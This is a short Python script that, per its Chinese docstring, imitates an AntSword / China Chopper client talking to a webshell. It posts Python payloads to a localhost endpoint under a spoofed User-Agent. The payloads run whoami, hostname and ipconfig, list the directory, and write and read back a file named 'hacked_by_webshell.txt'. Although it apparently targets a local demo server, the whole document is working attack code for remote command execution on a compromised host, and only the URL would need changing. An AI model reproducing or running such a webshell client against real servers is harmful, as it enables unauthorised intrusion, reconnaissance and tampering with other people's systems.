# -*- coding: utf-8 -*-
"""webshell_client.py —— 模拟蚁剑(AntSword)/中国菜刀 连接一句话木马。"""
import urllib.request
import urllib.parse

URL = "http://127.0.0.1:8765/shell"


def run(payload):
    data = urllib.parse.urlencode({"cmd": payload}).encode()
    req = urllib.request.Request(URL, data=data, headers={"User-Agent": "AntSword-like"})
    with urllib.request.urlopen(req, timeout=15) as r:
        return r.read().decode("utf-8", "ignore")


steps = [
    ("连接测试", "print('[连接成功] WebShell 已上线')"),
    ("whoami", "import subprocess; print(subprocess.getoutput('whoami'))"),
    ("hostname", "import subprocess; print(subprocess.getoutput('hostname'))"),
    ("ipconfig", "import subprocess; o=subprocess.getoutput('ipconfig'); print('\\n'.join(o.splitlines()[:14]))"),
    ("目录列表 dir", "import os; print('\\n'.join(os.listdir('.')))"),
    ("写入文件", "open('hacked_by_webshell.txt','w').write('webshell file-write demo ok\\n'); print('[已写入] hacked_by_webshell.txt')"),
    ("读取文件验证", "print(open('hacked_by_webshell.txt').read())"),
]

for label, payload in steps:
    print(f"\n===== [蚁剑] {label} =====")
    print(f"> payload: {payload[:58]}")
    print(run(payload).rstrip())
